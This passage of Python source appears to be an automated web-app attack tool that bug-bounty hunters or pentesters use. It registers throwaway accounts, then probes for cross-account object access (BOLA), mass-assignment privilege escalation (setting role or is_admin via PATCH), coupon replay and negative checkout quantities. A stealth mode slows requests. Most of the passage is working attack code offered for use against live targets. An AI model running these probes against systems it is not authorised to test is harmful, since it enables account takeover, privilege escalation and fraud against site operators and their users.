    reg_attempts = ([env_register] if env_register else []) + register_paths
    login_attempts = ([env_login] if env_login else []) + login_paths

    # 4) identity A: register (cheapest first), fall back to login vocab.
    ident_a: dict | None = None
    reason = "no_endpoint"
    for path in reg_attempts[:6]:
        ident_a, reason, used = _try_auth_post(target, client, path, {"email": email_a, "password": pw_a}, deadline, pause, fb_key if "firebase" in path or path == reg_attempts[0] else "")
        signals["requests"] = int(signals["requests"]) + used
        if ident_a:
            break
        if reason in ("captcha", "verification_required", "deadline"):
            break  # terminal for the whole vocab: every register path will answer the same way
        if _expired(deadline):
            signals["deadline_partial"] = True
            break
    if not ident_a:
        for path in login_attempts[:4]:
            ident_a, reason2, used = _try_auth_post(target, client, path, {"email": email_a, "password": pw_a}, deadline, pause)
            signals["requests"] = int(signals["requests"]) + used
            if ident_a:
                break
            if _expired(deadline):
                signals["deadline_partial"] = True
                break

    # 5) identity B (cross-tenant). If registration closed after A, B may reuse login only.
    ident_b: dict | None = None
    reason_b = "no_credential"
    if ident_a and not _expired(deadline):
        for path in reg_attempts[:4]:
            ident_b, reason_b, used = _try_auth_post(target, client, path, {"email": email_b, "password": pw_b}, deadline, pause)
            signals["requests"] = int(signals["requests"]) + used
            if ident_b:
                break
            if _expired(deadline):
                signals["deadline_partial"] = True
                break
        if not ident_b:
            signals["identity_b_reason"] = reason_b

    if ident_a:
        signals["auth_mode"] = "registered" if "register" in (ident_a.get("obtained_via") or "") else "existing_login"
        if fb_key and (ident_a.get("auth_provider") == "firebase"):
            signals["auth_mode"] = "firebase_identitytoolkit"
    else:
        signals["auth_mode"] = "unavailable"
        signals["reason"] = reason
    signals["identity_a"], signals["identity_b"] = _identity_view(ident_a), _identity_view(ident_b)

    state.update({
        "origin": origin,
        "identity_a": ident_a,
        "identity_b": ident_b,
        "auth_mode": signals["auth_mode"],
        "register_paths_tried": reg_attempts[:6],
        "login_paths_tried": login_attempts[:4],
        "js_literals": literals[:40],
        "js_templates": templates[:20],
        "firebase_key": fb_key,
    })
    signals["state_file"] = _save_state(origin, state_file, state)
    return {"endpoints": endpoints, "params": params, "assets": assets, "candidate_findings": [], "signals": signals}


# ---------------------------------------------------------------- bola oracle

def _normalize_body(resp: _Resp) -> str:
    """Comparable body view: JSON with volatile keys stripped, whitespace-collapsed, capped.

    The 8 KB cap bounds similarity-comparison CPU on large pages; full reads are already
    bounded by MAX_BODY_BYTES (2 MB) upstream. Truncation is symmetric (same cap both
    sides), so it cannot invent a mismatch, only dilute score granularity on >8 KB bodies.
    """
    raw = resp.content[:8000]
    try:
        data = json.loads(raw.decode("utf-8", "replace"))

        def strip(node):
            if isinstance(node, dict):
                return {k: strip(v) for k, v in node.items() if not VOLATILE_KEY_RE.match(str(k))}
            if isinstance(node, list):
                return [strip(v) for v in node]
            return node

        raw = json.dumps(strip(data), sort_keys=True, separators=(",", ":")).encode("utf-8")
    except (json.JSONDecodeError, UnicodeDecodeError):
        raw = re.sub(rb"\s+", b" ", raw).strip()
    return raw.decode("utf-8", "replace")[:8000]


def _similarity(a: str, b: str) -> float:
    if not a and not b:
        return 1.0
    if not a or not b:
        return 0.0
    if a == b:
        return 1.0
    return difflib.SequenceMatcher(None, a, b).ratio()


def _harvest_ids(json_body, limit: int = 4) -> list[tuple[str, str]]:
    found: list[tuple[str, str]] = []

    def walk(node):
        if len(found) >= limit:
            return
        if isinstance(node, dict):
            for k, v in node.items():
                if isinstance(v, (str, int)) and not isinstance(v, bool):
                    s = str(v)
                    if ID_KEY_RE.match(str(k)) and 1 <= len(s) <= 64 and ID_PARAM_RE.search(str(k)):
                        found.append((str(k), s))
                elif isinstance(v, (dict, list)):
                    walk(v)
        elif isinstance(node, list):
            for item in node[:12]:
                walk(item)

    walk(json_body)
    uniq: list[tuple[str, str]] = []
    for kv in found:
        if kv not in uniq:
            uniq.append(kv)
    return uniq[:limit]


def _build_object_urls(target: str, client, state: dict, endpoint_list: list[str],
                       deadline: float, pause_s: float, signals: dict, ident_a: dict) -> list[str]:
    origin = _origin(target)
    urls: list[str] = []
    for e in endpoint_list:
        urls.append(e if "://" in e else urljoin(origin + "/", e.lstrip("/")))
    if urls:
        return urls[:25]

    literals = state.get("js_literals") or []
    templates = state.get("js_templates") or []
    # Harvest IDs from own-account readable literals (GET as A).
    harvested: list[str] = []
    for lit in literals[:10]:
        if _expired(deadline):
            break
        url = urljoin(origin + "/", lit.lstrip("/"))
        try:
            r = _bounded(client, "GET", url, **_request_kwargs(ident_a))
        except httpx.HTTPError:
            continue
        time.sleep(pause_s)
        if r.status_code != 200:
            continue
        try:
            body = r.json()
        except (json.JSONDecodeError, UnicodeDecodeError):
            continue
        for _key, value in _harvest_ids(body):
            harvested.append(value)
        if harvested:
            break
    harvested = list(dict.fromkeys(harvested))[:4]
    signals["harvested_ids"] = len(harvested)

    # Parameterized templates x harvested ids (plus id+1 siblings for numeric ids).
    for tpl in templates[:6]:
        for value in harvested[:3]:
            built = tpl.replace("${id}", value).replace(":id", value).replace("%s", value)
            if built.endswith("/") and not value:
                continue
            urls.append(urljoin(origin + "/", built.lstrip("/")))
            if value.isdigit():
                urls.append(urljoin(origin + "/", tpl.replace("${id}", str(int(value) + 1)).replace(":id", str(int(value) + 1)).replace("%s", str(int(value) + 1)).lstrip("/")))
    # Object-noun literals + "/<id>" form.
    for lit in literals:
        if not OBJECT_NOUN_RE.search(lit):
            continue
        for value in harvested[:2]:
            urls.append(urljoin(origin + "/", (lit.rstrip("/") + "/" + value)))
    uniq: list[str] = []
    for u in urls:
        if u not in uniq:
            uniq.append(u)
    return uniq[:25]


def mode_bola(target: str, client, *, timeout_s: float, deadline: float, stealth: bool = False,
              state_file: str | None = None, endpoint_list: list[str] | None = None,
              user_id: str | None = None, auth_header: str | None = None, **_: object) -> dict:
    origin = _origin(target)
    pause = 2.5 if stealth else 0.2
    signals: dict = {"mode": "bola"}
    if user_id:
        signals["bola_user_id"] = user_id
    candidates: list[dict] = []
    state = _load_state(origin, state_file)
    ident_a = _resolve_identity(state, auth_header)
    ident_b = state.get("identity_b")
    if not ident_a or not (ident_a.get("token") or ident_a.get("cookie")):
        signals["bola_skipped"] = "no_identity"
        signals["auth_mode"] = state.get("auth_mode", "unavailable")
        signals["hint"] = "run --mode bootstrap --allow-write first, or set BH_AUTH_TOKEN_A/B"
        return {"endpoints": [], "params": [], "assets": [], "candidate_findings": [], "signals": signals}
    if not ident_b or not (ident_b.get("token") or ident_b.get("cookie")):
        signals["bola_skipped"] = "needs_two_identities"
        signals["hint"] = "BOLA oracle needs identity B (BH_AUTH_TOKEN_B or a second registered account)"
        return {"endpoints": [], "params": [], "assets": [], "candidate_findings": [], "signals": signals}

    object_urls = _build_object_urls(target, client, state, endpoint_list or [], deadline, pause, signals, ident_a)
    signals["object_urls_planned"] = len(object_urls)
    tested = secure = public = same_diff = 0
    for url in object_urls:
        if _expired(deadline):
            signals["deadline_partial"] = True
            break
        try:
            r_a = _bounded(client, "GET", url, **_request_kwargs(ident_a))
            time.sleep(pause)
            r_b = _bounded(client, "GET", url, **_request_kwargs(ident_b))
            time.sleep(pause)
            r_n = _bounded(client, "GET", url)
        except httpx.HTTPError:
            continue
        tested += 1
        body_a = _normalize_body(r_a)
        anon_protected = r_n.status_code in PROTECTED_STATUSES
        if r_a.status_code != 200:
            continue
        if not anon_protected and _similarity(body_a, _normalize_body(r_n)) >= SIMILARITY_THRESHOLD:
            public += 1
            signals.setdefault("public_urls", []).append(url)
            continue
        if r_b.status_code == 200:
            sim = _similarity(body_a, _normalize_body(r_b))
            if anon_protected and sim >= SIMILARITY_THRESHOLD:
                candidates.append({
                    "verifier_type": "bola_cross_identity_diff",
                    "title": f"BOLA: identity B reads identity A's object at {urlparse(url).path}",
                    "affected_asset": url,
                    "cve_cwe": "CWE-639",
                    "severity": "HIGH",
                    "owner_status": r_a.status_code,
                    "attacker_status": r_b.status_code,
                    "unauth_status": r_n.status_code,
                    "similarity": round(sim, 3),
                    "proof_summary": f"GET {url}: owner(A)=200, attacker(B)=200 with body similarity {sim:.2f} (volatile fields stripped), anonymous={r_n.status_code} protected. Identity B reads A's object without ownership check.",
                })
            elif sim >= SIMILARITY_THRESHOLD:
                same_diff += 1
            else:
                secure += 1
        elif r_b.status_code in PROTECTED_STATUSES or r_b.status_code == 404:
            secure += 1
        notes_entry = {"url": url, "owner": r_a.status_code, "attacker": r_b.status_code, "anon": r_n.status_code}
        signals.setdefault("url_matrix", []).append(notes_entry)
    signals.update({"object_urls_tested": tested, "secure": secure, "public": public,
                    "bola_candidates": len(candidates), "enumeration_notes": same_diff})
    return {"endpoints": object_urls, "params": [], "assets": [{"type": "endpoint", "identifier": u, "detail": "bola-object-url"} for u in object_urls[:25]],
            "candidate_findings": candidates, "signals": signals}


# ---------------------------------------------------------------- mass assignment

def _values_equal(a: object, b: object) -> bool:
    if isinstance(a, bool) or isinstance(b, bool):
        return bool(a) == bool(b)
    try:
        return float(a) == float(b)  # type: ignore[arg-type]
    except (TypeError, ValueError):
        return str(a) == str(b)


def mode_mass_assign(target: str, client, *, timeout_s: float, deadline: float, stealth: bool = False,
                     state_file: str | None = None, allow_write: bool = False,
                     endpoint_list: list[str] | None = None, escalation_field: str | None = None,
                     escalation_value: object = None, auth_header: str | None = None, **_: object) -> dict:
    origin = _origin(target)
    pause = 2.5 if stealth else 0.2
    signals: dict = {"mode": "mass_assign"}
    candidates: list[dict] = []
    if not allow_write:
        signals["mass_assign_skipped"] = "write_not_allowed"
        return {"endpoints": [], "params": [], "assets": [], "candidate_findings": [], "signals": signals}
    state = _load_state(origin, state_file)
    ident_a = _resolve_identity(state, auth_header)
    if not ident_a or not (ident_a.get("token") or ident_a.get("cookie")):
        signals["mass_assign_skipped"] = "no_identity"
        return {"endpoints": [], "params": [], "assets": [], "candidate_findings": [], "signals": signals}
    if ident_a.get("obtained_via") == "operator_flag":
        signals["identity_source"] = "auth_header"

    # Reward-qualifying field supplied by the orchestrator is tested FIRST, ahead of generic fields.
    fields = list(MASS_ASSIGN_FIELDS)
    if escalation_field:
        val = _coerce_value(escalation_value) if escalation_value is not None else "pro"
        fields = [(escalation_field, val)] + [(f, v) for (f, v) in fields if f != escalation_field]
        signals["escalation_target"] = f"{escalation_field}={val}"

    literals = state.get("js_literals") or []
    ep_candidates = endpoint_list or [l for l in literals if PROFILE_PATH_RE.search(l)]
    ep_urls = [e if "://" in e else urljoin(origin + "/", e.lstrip("/")) for e in ep_candidates[:3]]
    if not ep_urls:
        ep_urls = [urljoin(origin + "/", p.lstrip("/")) for p in ("/api/profile", "/api/me", "/api/user/me")]
    tested_fields = 0
    for url in ep_urls:
        if _expired(deadline):
            signals["deadline_partial"] = True
            break
        try:
            base = _bounded(client, "GET", url, **_request_kwargs(ident_a))
        except httpx.HTTPError:
            continue
        time.sleep(pause)
        if base.status_code != 200:
            continue
        try:
            base_json = base.json()
        except (json.JSONDecodeError, UnicodeDecodeError):
            continue
        if not isinstance(base_json, dict):
            continue
        signals.setdefault("profile_endpoints", []).append(url)
        for field, value in fields:
            if tested_fields >= 8 or _expired(deadline):
                break
            if field in base_json and _values_equal(base_json[field], value):
                continue  # already elevated; injecting proves nothing
            tested_fields += 1
            try:
                put = _bounded(client, "PATCH", url, json={field: value}, **_request_kwargs(ident_a))
                time.sleep(pause)
                if put.status_code in (405, 501):
                    put = _bounded(client, "PUT", url, json={field: value}, **_request_kwargs(ident_a))
                    time.sleep(pause)
                back = _bounded(client, "GET", url, **_request_kwargs(ident_a))
            except httpx.HTTPError:
                continue
            time.sleep(pause)
            try:
                back_json = back.json() if back.status_code == 200 else {}
            except (json.JSONDecodeError, UnicodeDecodeError):
                back_json = {}
            readback = isinstance(back_json, dict) and field in back_json and _values_equal(back_json[field], value)
            restore_status = ""
            original = base_json.get(field, None)
            try:
                if original is not None:
                    rp = _bounded(client, "PATCH", url, json={field: original}, **_request_kwargs(ident_a))
                else:
                    rp = _bounded(client, "PATCH", url, json={field: None}, **_request_kwargs(ident_a))
                restore_status = f"restore_http_{rp.status_code}"
            except httpx.HTTPError:
                restore_status = "restore_failed"
            time.sleep(pause)
            if readback:
                candidates.append({
                    "verifier_type": "mass_assignment_readback",
                    "title": f"Mass assignment: '{field}' accepted and persisted via {urlparse(url).path}",
                    "affected_asset": url,
                    "cve_cwe": "CWE-915",
                    "severity": "HIGH" if field in ("role", "is_admin", "isAdmin", "permissions", "balance") else "MEDIUM",
                    "parameter": field,
                    "baseline_value": json.dumps(base_json.get(field, "«absent»"))[:120],
                    "injected_value": json.dumps(value)[:120],
                    "readback_confirmed": True,
                    "restore_status": restore_status,
                    "proof_summary": f"PATCH {url} {{{field}: {json.dumps(value)[:80]}}} -> read-back GET shows field set to injected value (silent-ignore ruled out). Original restored: {restore_status}.",
                })
    signals["fields_tested"] = tested_fields
    signals["mass_assign_candidates"] = len(candidates)
    return {"endpoints": ep_urls, "params": [f for f, _ in MASS_ASSIGN_FIELDS], "assets": [],
            "candidate_findings": candidates, "signals": signals}


# ---------------------------------------------------------------- logic abuse

def mode_logic_abuse(target: str, client, *, timeout_s: float, deadline: float, stealth: bool = False,
                     state_file: str | None = None, allow_write: bool = False,
                     endpoint_list: list[str] | None = None, escalation_field: str | None = None,
                     escalation_value: object = None, auth_header: str | None = None, **_: object) -> dict:
    origin = _origin(target)
    pause = 2.5 if stealth else 0.2
    signals: dict = {"mode": "logic_abuse"}
    candidates: list[dict] = []
    if not allow_write:
        signals["logic_abuse_skipped"] = "write_not_allowed"
        return {"endpoints": [], "params": [], "assets": [], "candidate_findings": [], "signals": signals}
    state = _load_state(origin, state_file)
    ident_a = _resolve_identity(state, auth_header)
    if not ident_a or not (ident_a.get("token") or ident_a.get("cookie")):
        signals["logic_abuse_skipped"] = "no_identity"
        return {"endpoints": [], "params": [], "assets": [], "candidate_findings": [], "signals": signals}
    if ident_a.get("obtained_via") == "operator_flag":
        signals["identity_source"] = "auth_header"
    if escalation_field:
        val = _coerce_value(escalation_value) if escalation_value is not None else "pro"
        signals["escalation_target"] = f"{escalation_field}={val}"
        signals["escalation_note"] = "attribute escalation is exercised by --mode mass_assign"

    literals = state.get("js_literals") or []
    coupon_urls = [e if "://" in e else urljoin(origin + "/", e.lstrip("/"))
                   for e in [l for l in literals if COUPON_PATH_RE.search(l)]]
    if endpoint_list:
        coupon_urls += [e if "://" in e else urljoin(origin + "/", e.lstrip("/")) for e in endpoint_list if COUPON_PATH_RE.search(e)]
    signals["coupon_endpoints"] = coupon_urls[:4]
    for url in coupon_urls[:2]:
        if _expired(deadline):
            signals["deadline_partial"] = True
            break
        try:
            base = _bounded(client, "GET", url, **_request_kwargs(ident_a))
            time.sleep(pause)
        except httpx.HTTPError:
            continue
        base_text = base.text[:2000]
        code = ""
        try:
            bj = base.json()
            if isinstance(bj, dict):
                for k, v in bj.items():
                    if isinstance(v, str) and re.fullmatch(r"[A-Za-z0-9\-_]{3,24}", v) and re.search(r"coupon|code|discount|promo", str(k), re.IGNORECASE):
                        code = v
                        break
        except (json.JSONDecodeError, UnicodeDecodeError):
            pass
        if not code:
            code = "SAVE10"
        applied_statuses: list[int] = []
        for verb in ("PUT", "POST"):
            try:
                r1 = _bounded(client, verb, url, json={"code": code}, **_request_kwargs(ident_a))
                time.sleep(pause)
                r2 = _bounded(client, verb, url, json={"code": code}, **_request_kwargs(ident_a))  # replay, same identity
                time.sleep(pause)
            except httpx.HTTPError:
                continue
            applied_statuses += [r1.status_code, r2.status_code]
            if r1.status_code in (404, 405):
                continue
            try:
                back = _bounded(client, "GET", url, **_request_kwargs(ident_a))
            except httpx.HTTPError:
                continue
            time.sleep(pause)
            back_text = back.text[:2000]
            code_visible = code.lower() in back_text.lower()
            state_changed = back_text != base_text
            if r1.status_code < 400 and (code_visible or state_changed):
                candidates.append({
                    "verifier_type": "logic_abuse_readback",
                    "title": f"Checkout logic abuse: coupon '{code}' replayable at {urlparse(url).path}",
                    "affected_asset": url,
                    "cve_cwe": "CWE-841",
                    "severity": "MEDIUM",
                    "parameter": "code",
                    "injected_value": code,
                    "baseline_status": base.status_code,
                    "apply_statuses": applied_statuses[:4],
                    "readback_confirmed": True,
                    "proof_summary": f"Coupon '{code}' applied twice via {verb} {url}; read-back shows code/discount present after replay (statuses {r1.status_code}/{r2.status_code}). No single-use enforcement observed.",
                })
                break
    # checkout/cart tampering: only explicitly supplied endpoints, read-back gated.
    for e in (endpoint_list or []):
        url = e if "://" in e else urljoin(origin + "/", e.lstrip("/"))
        if not CHECKOUT_PATH_RE.search(url) or _expired(deadline):
            continue
        try:
            base = _bounded(client, "GET", url, **_request_kwargs(ident_a))
            time.sleep(pause)
            if base.status_code != 200:
                continue
            patched = _bounded(client, "PATCH", url, json={"quantity": -1}, **_request_kwargs(ident_a))
            time.sleep(pause)
            back = _bounded(client, "GET", url, **_request_kwargs(ident_a))
        except httpx.HTTPError:
            continue
        time.sleep(pause)
        accepted = patched.status_code < 400 and back.text != base.text
        if accepted:
            candidates.append({
                "verifier_type": "logic_abuse_readback",
                "title": f"Checkout logic abuse: quantity=-1 accepted at {urlparse(url).path}",
                "affected_asset": url,
                "cve_cwe": "CWE-841",
                "severity": "MEDIUM",
                "parameter": "quantity",
                "injected_value": -1,
                "baseline_status": base.status_code,
                "apply_statuses": [patched.status_code],
                "readback_confirmed": True,
                "proof_summary": f"PATCH {url} quantity=-1 accepted (HTTP {patched.status_code}) and read-back body differs from baseline: negative quantity not rejected server-side.",
            })
        # Intentionally conservative: probe only the first matching checkout endpoint per
        # run (each probe is a write). Later endpoints get tested in a follow-up wave.
        break
    signals["logic_abuse_candidates"] = len(candidates)
    return {"endpoints": coupon_urls[:4], "params": ["code", "quantity", "price"], "assets": [],
            "candidate_findings": candidates, "signals": signals}


MODES = {
    "bootstrap": mode_bootstrap,
    "bola": mode_bola,
    "mass_assign": mode_mass_assign,
    "logic_abuse": mode_logic_abuse,
}


def run_tier2(target: str, *, mode: str = "bootstrap", timeout_s: float = 15.0,
              stealth: bool = False, budget_s: float = 105.0, allow_write: bool = False,
              state_file: str | None = None, endpoint_list: list[str] | None = None,
              escalation_field: str | None = None, escalation_value: object = None,
              auth_header: str | None = None, user_id: str | None = None) -> dict:
    if mode not in MODES:
        raise ValueError(f"unknown mode '{mode}' (choose: {', '.join(MODES)})")
    deadline = time.monotonic() + max(15.0, budget_s)
    with httpx.Client(headers=DEFAULT_HEADERS, follow_redirects=False, timeout=timeout_s, verify=True) as client:
        return MODES[mode](
            target, client, timeout_s=timeout_s, deadline=deadline, stealth=stealth,
            state_file=state_file, allow_write=allow_write, endpoint_list=endpoint_list,
            escalation_field=escalation_field, escalation_value=escalation_value,
            auth_header=auth_header, user_id=user_id,
        )


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Tier-2 authenticated logic-abuse probes (identity bootstrap, BOLA oracle, mass assignment, checkout tampering).")
    parser.add_argument("--mode", default="bootstrap")
    parser.add_argument("--attempt", type=int, default=1)
    parser.add_argument("--stealth", action="store_true")
    parser.add_argument("--timeout", type=float, default=15.0)
    parser.add_argument("--budget-s", type=float, default=105.0,
                        help="monotonic work budget; probes stop at the deadline and emit partial results")
    parser.add_argument("--allow-write", action="store_true",
                        help="permit state-changing requests (registration, PATCH/PUT); planner tiers mark these INTRUSIVE")
    parser.add_argument("--state-file", default=None, help="identity state file (default $BH_AUTH_STATE_DIR/<origin-hash>.json)")
    parser.add_argument("--endpoints", default=None, help="comma-separated object/checkout endpoint URLs to target explicitly")
    parser.add_argument("--escalation-field", default=None,
                        help="reward-qualifying attribute to escalate (e.g. tier, plan, role); tested first in mass_assign")
    parser.add_argument("--escalation-value", default=None,
                        help="value to escalate --escalation-field to (e.g. pro, admin); coerced to bool/int/float/json when possible")
    parser.add_argument("--auth-header", default=None,
                        help="explicit session credential ('Authorization: Bearer <tok>' or raw token) when no bootstrap state exists")
    parser.add_argument("--user-id", default=None, help="object/subject id for the BOLA oracle")
    parser.add_argument("target", help="Target HTTP/HTTPS URL or hostname")
    args = parser.parse_args(argv)
    endpoint_list = [e.strip() for e in (args.endpoints or "").split(",") if e.strip()] or None
    try:
        result = run_tier2(args.target, mode=args.mode, timeout_s=args.timeout, stealth=args.stealth,
                           budget_s=args.budget_s, allow_write=args.allow_write,
                           state_file=args.state_file, endpoint_list=endpoint_list,
                           escalation_field=args.escalation_field, escalation_value=args.escalation_value,
                           auth_header=args.auth_header, user_id=args.user_id)
        print(json.dumps(result))
        return 0
    except Exception as exc:  # contract: machine-readable failure, exit 1
        print(json.dumps({"error": str(exc), "endpoints": [], "candidate_findings": []}), file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
